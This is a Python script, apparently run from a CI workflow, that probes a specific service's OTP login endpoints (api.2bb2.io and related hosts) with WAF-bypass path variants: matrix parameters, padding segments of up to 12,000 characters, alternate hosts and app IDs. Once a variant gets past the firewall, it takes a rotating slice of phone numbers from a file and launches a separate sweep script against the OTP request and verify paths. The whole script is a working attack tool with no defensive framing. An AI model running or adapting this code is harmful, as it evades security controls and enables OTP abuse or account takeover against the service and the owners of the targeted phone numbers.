#!/usr/bin/env python3
"""R6 relay v3 (matrix-param WAF bypass, P228/P230):
  probes hosts/app-ids/path-forms; if any reaches app level -> sweep a rotating slice (SLICE_K=12).
  Rotation persisted in out/rot.txt (committed by workflow). Slice passed via out/slice.txt + PHONES_FILE.
"""
import json, time, uuid, urllib.request, urllib.error, os, subprocess, sys

BASE = "https://api.2bb2.io"
UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148"
PROBE_BODY = {"data": {"channel": "PHONE", "value": "+961 70 000123", "purpose": "LOGIN"}}
SLICE_K = int(os.environ.get("SLICE_K", "12"))

# (base, req_path, ver_path, label, app_id, platform)
def _pad(n):
    return "A" * n
CANDS = [
    (BASE, "/api/v2/auth;x=1/otp/request", "/api/v2/auth;x=1/otp/verify", "semi_auth", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth;d=" + _pad(1000) + "/otp/request", "/api/v2/auth;d=" + _pad(1000) + "/otp/verify", "pad_1k", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth;d=" + _pad(3000) + "/otp/request", "/api/v2/auth;d=" + _pad(3000) + "/otp/verify", "pad_3k", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth;d=" + _pad(8000) + "/otp/request", "/api/v2/auth;d=" + _pad(8000) + "/otp/verify", "pad_8k", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth;d=" + _pad(12000) + "/otp/request", "/api/v2/auth;d=" + _pad(12000) + "/otp/verify", "pad_12k", "io.bb2.client", "ios"),
    ("https://apiss.ardkon.com", "/api/v2/auth;x=1/otp/request", "/api/v2/auth;x=1/otp/verify", "host_apiss_semi_auth", "io.bb2.client", "ios"),
    ("https://api-v2.2bb2.io", "/api/v2/auth;x=1/otp/request", "/api/v2/auth;x=1/otp/verify", "host_apiv2_semi_auth", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth;x=1/otp/request", "/api/v2/auth;x=1/otp/verify", "app_client1_semi_auth", "client1.bb2.io", "ios"),
    (BASE, "/api/v2/auth;x=1/otp;y=1/request", "/api/v2/auth;x=1/otp;y=1/verify", "semi_both", "io.bb2.client", "ios"),
    (BASE, "/api/v2/auth/otp;x=1/request", "/api/v2/auth/otp;x=1/verify", "semi_x1", "io.bb2.client", "ios"),
]

def call(method, path, body=None, timeout=25, base=None, app=None, plat=None):
    h = {"X-App-Id": app or "io.bb2.client", "X-Country-Code": "LB", "X-Device-Id": str(uuid.uuid4()),
         "Client-Platform": plat or "ios", "X-App-Version": "3.2.1", "Accept": "application/json",
         "User-Agent": UA, "Accept-Language": "en-LB,en;q=0.9"}
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    req = urllib.request.Request((base or BASE) + path, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(4000).decode("utf-8", "replace"), round(time.time() - t0, 2)
    except urllib.error.HTTPError as e:
        return e.code, e.read(4000).decode("utf-8", "replace"), round(time.time() - t0, 2)
    except Exception as e:
        return 0, str(e)[:200], round(time.time() - t0, 2)

def is_waf(code, resp):
    r = (resp or "").lstrip()
    return code == 403 and not r.startswith("{")

def main():
    os.makedirs("out", exist_ok=True)
    runid = os.environ.get("GITHUB_RUN_ID", "local")
    try: ip = urllib.request.urlopen("https://api.ipify.org", timeout=10).read().decode()
    except Exception: ip = "?"
    tsf = time.strftime("%FT%TZ", time.gmtime())
    pfile = "out/otpprobe-%s.jsonl" % runid
    def w(rec):
        rec = dict(rec, ip=ip, ts=tsf)
        with open(pfile, "a") as f: f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        print("PROBE", json.dumps(rec, ensure_ascii=False)[:320], flush=True)

    c, r, d = call("GET", "/api/v2/cms/countries")
    w({"name": "control_cms", "status": c, "resp": r[:300], "dt": d})
    c0, r0, d0 = call("POST", "/api/v2/auth/otp/request", PROBE_BODY)
    w({"name": "control_oldpath", "status": c0, "resp": r0[:300], "dt": d0})
    time.sleep(0.6)

    chosen = None; first = None
    for base, reqp, verp, label, app, plat in CANDS:
        c, r, d = call("POST", reqp, PROBE_BODY, base=base, app=app, plat=plat)
        waf = is_waf(c, r)
        w({"name": "mtx_" + label, "status": c, "waf": waf, "resp": r[:400], "dt": d,
           "base": base, "path": reqp[:100], "plen": len(reqp), "app": app})
        if first is None: first = (c, r, base, reqp, app, plat)
        if c != 0 and not waf:
            chosen = (c, r, base, reqp, verp, label, app, plat)
            break
        time.sleep(0.6)

    if chosen:
        c, r, base, reqp, verp, label, app, plat = chosen
        w({"status": c, "base": base, "path": reqp[:100], "plen": len(reqp), "verify_path": verp[:100], "bypass": label,
           "app": app, "resp": r[:600]})
        try: rot = int(open("out/rot.txt").read().strip())
        except Exception: rot = 0
        phones = [l.strip() for l in open("phones.txt") if l.strip() and not l.startswith("#")]
        n = len(phones); K = min(SLICE_K, n)
        start = (rot * K) % n
        sel = [phones[(start + i) % n] for i in range(K)]
        open("out/slice.txt", "w").write("\n".join(sel) + "\n")
        print("MATRIX_OPEN -> sweep slice rot=%d start=%d k=%d via %s %s" % (rot, start, K, label, c), flush=True)
        env = dict(os.environ, OTP_REQ_PATH=reqp, OTP_VER_PATH=verp, OTP_BASE=base, OTP_APP=app,
                   OTP_PLAT=plat, PHONES_FILE="out/slice.txt")
        try:
            subprocess.run([sys.executable, "scripts/sweep.py", "0", "1", "1.1"], timeout=1800, env=env)
        except Exception as e:
            print("SWEEP_ERR", e, flush=True)
        open("out/rot.txt", "w").write(str(rot + 1) + "\n")
    else:
        c, r, base, reqp, app, plat = first or (c0, r0, BASE, "/api/v2/auth/otp/request", "io.bb2.client", "ios")
        w({"status": c, "base": base, "path": reqp[:100], "plen": len(reqp), "bypass": None, "resp": (r or "")[:600]})
        print("MATRIX_CLOSED (all waf)", c, flush=True)
    print("CHECK50_DONE", flush=True)

if __name__ == "__main__":
    main()
